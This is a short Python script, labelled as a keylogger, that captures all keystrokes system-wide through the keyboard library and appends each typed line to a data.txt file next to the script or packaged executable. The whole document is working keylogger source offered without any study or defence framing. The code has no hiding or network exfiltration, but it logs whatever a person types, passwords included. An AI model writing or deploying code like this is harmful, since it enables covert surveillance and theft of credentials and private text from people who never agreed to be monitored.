### Keylogger ###

import keyboard
import os 
import sys

def get_base_bath():
    if getattr(sys, 'frozen', False):
        return os.path.dirname(sys.executable)
    return os.path.dirname(os.path.abspath(__file__))

base_dir = get_base_bath()
path = os.path.join(base_dir, "data.txt")

current_line = []
print(f"saving data to: {path}")

print("listening...")
while True:
    event = keyboard.read_event()
    if event.event_type == keyboard.KEY_DOWN:
        key = event.name

        if key == "backspace":
            if len(current_line) > 0:
                current_line.pop()
                print("\b \b", end="", flush=True)

        elif key == "space":
            current_line.append(" ")
            print(" ", end="", flush=True)

        elif key == "enter":
            print()
            with open(path, 'a') as data_file:
                full_text = "".join(current_line)
                data_file.write(full_text + "\n") 
            current_line = []

        elif len(key) == 1:
            current_line.append(key)
            print(key, end="", flush=True)

